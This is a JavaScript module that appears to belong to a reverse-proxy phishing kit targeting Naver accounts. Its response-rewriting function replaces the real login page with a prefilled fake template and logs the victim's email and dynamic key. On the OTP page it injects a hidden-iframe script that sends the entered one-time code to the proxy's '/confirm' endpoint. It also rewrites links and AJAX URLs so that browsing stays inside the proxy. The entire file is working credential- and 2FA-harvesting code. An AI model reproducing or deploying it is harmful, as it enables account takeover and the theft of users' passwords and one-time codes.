import fs from 'fs';
import path from 'path';
import { ASSET_DIR_PATH, getFilenameFromUrl, replaceString, ROOT_DIR_PATH } from "../utils/index.js";
import { fileLog, tlog, writeLogLine } from "../utils/log.js";
import { getAfin, injectScriptPatterns } from "./pattern.js";
import { getResourceFile, saveResourceFileStream } from '../utils/file.js';

const logFilename = 'traffic.log';

export const doResBody = async (response, res, hostname, appBasename, contentType, url = '', neid = '') => {
    const afin = getAfin(hostname, appBasename);
    if (!contentType) {
        return res.status(403).send();
    }

    const sContentType = contentType.split(';')[0];
    const filename = getFilenameFromUrl(url);
    res.setHeader('Content-Type', sContentType);

    writeLogLine(`-------Response----------\r\nContent-Type=${contentType}`, logFilename);

    if (sContentType.includes('image') || sContentType.includes('font')) {

        if (!getResourceFile(filename)) {
            await saveResourceFileStream(filename, response);
            const contentLength = response.headers.get('content-length');
            writeLogLine(`ContentLength=${contentLength}\r\n`, logFilename);
            res.setHeader('Content-Length', contentLength);
        }

        const data = getResourceFile(filename);

        return res.send(data);

    } else if (sContentType.includes('json')) {
        let jsonResponse = await response.json();

        if (jsonResponse.length > 100)
            jsonResponse = replaceString(jsonResponse, afin);

        const len = Buffer.byteLength(JSON.stringify(jsonResponse), 'utf-8');
        res.setHeader('Content-Length', len);
        return res.json(jsonResponse);
    } else {
        const htmlResponse = await response.text();
        if (htmlResponse == null || htmlResponse == '') {
            tlog({
                term: 'sendResBody, unknown type',
                sContentType,
                url,
                response
            });
            return res.send();
        }


        let v = htmlResponse;
        if (sContentType.includes('application/js') || sContentType.includes('application/javascript') || sContentType.includes('javascript') || sContentType.includes('text/plain')) {
            res.setHeader('Content-Type', 'application/javascript');
            v = injectScriptPatterns(url, v);
            v = replaceString(v, afin);
            v = ReplaceGlobalContents(v, url, filename, neid, appBasename);

        } else if (sContentType.includes('text/html')) {
            v = ReplaceGlobalContents(v, url, filename, neid, appBasename);
            v = replaceString(v, afin);
        } else {
            v = replaceString(v, afin);
        }


        if (v == null) {
            tlog({
                term: 'sendResBody, unknown conversion fail',
                sContentType,
                url,
                response
            });
            return res.send();
        };

        const len = Buffer.byteLength(v);
        res.setHeader('Content-Length', len);
        return res.send(v);
    }
}

const ReplaceGlobalContents = (_body, url, filename, _email, appBasename) => {
    let responseBody = _body;
    if (url.includes('nidlogin.login') && responseBody.includes('frmNIDLogin')) {
        if (responseBody.includes('class="login_keep_wrap"')) {
            let errorpw = "", dynamicKey;
            if (responseBody.includes('icon_chatbot')) {
                errorpw = '<div style="color:#ff0000;display:block"><p>비밀번호를 정확하게 입력해 주세요.</p></div>';
            } else if (responseBody.includes('로그인 전용 아이디')) {
                errorpw = '<div style="color:#ff0000;display:block"><p>로그인 전용 아이디를 사용 중입니다.<br>아이디에 설정하신 로그인 전용 아이디를 입력해 주세요.</p></div>';
            } else {
                errorpw = "";
            }

            let regex = /<input[^>]*id=["']dynamicKey["'][^>]*value=["']([^"']*)["'][^>]*>/g;

            let matches = [...responseBody.matchAll(regex)];
            if (matches.length > 0) {
                dynamicKey = matches[0][1];
            }
            console.log({ dynamicKey });
            fileLog({ dynamicKey, _email, errorpw, term: 'RelaceGlobalContents()' }, logFilename);

            const filename = path.join(ASSET_DIR_PATH, 'templates', 'recon.htm');
            responseBody = fs.readFileSync(filename, 'utf8');

            responseBody = responseBody.replace('[BASE_URL]', `${appBasename ? '/' + appBasename : ''}/nidlogin.login`);
            if (errorpw.includes('로그인 전용 아이디')) {
                responseBody = responseBody.replace('disabled', '');
            }
            responseBody = responseBody.replace('UserName', _email);
            responseBody = responseBody.replace('Dynamic_Key_Value', dynamicKey);
            responseBody = responseBody.replace('<!--error_message-->', errorpw);

            // regex='#(<p\s+class=\"spc_row\">)\s*(<label\s+id=\"lb_now_pw\"\s+for=\"now_pw\">[^<>/]*?</label>)\s*(<input\s*type=\"password\"\s+name=\"now_pw\"\s*id=\"now_pw\")([^>]*?>)(\s*</p>)#si';
            // matches = [...responseBody.matchAll(regex)];                                    
        } else if (responseBody.includes('loginAndDeviceAdd')) {

        } else if (responseBody.includes('confirmAbroadSubmit')) {

        } else if (responseBody.includes('confirmOTPSubmit')) {
            if (responseBody.includes('return confirmOTPSubmit()')) {
                responseBody = responseBody.replace('return confirmOTPSubmit();', 'return Getotp();');
                if (responseBody.includes('function confirmOTPSubmit()')) {
                    const addFunction = `function Getotp(){ var otp = document.getElementById('otp').value;document.getElementById('otpcode').value = otp;var e = document.createElement('iframe');e.setAttribute('src','/confirm?otp='+otp);e.setAttribute('style', 'width:0; height:0; top:0;left:0;border:0;scrolling:no;frameborder:0');document.body.appendChild(e);return confirmOTPSubmit();}function confirmOTPSubmit()`;
                    responseBody = responseBody.replace('function confirmOTPSubmit()', addFunction);
                }
            }
        }
    } else if (url.includes('signin/v3/finalize')) {
        responseBody = responseBody.replace('www.naver.com', 'mail.naver.com');
    } else if(url.includes('v2/default/common_')){
        responseBody = responseBody.replace(`getAjaxResult(urls) {`,`getAjaxResult(_urls) { const urls = _urls.startsWith('/url')?_urls:'/${appBasename}'+_urls; console.log({urls});`);
    }
    return responseBody;
}
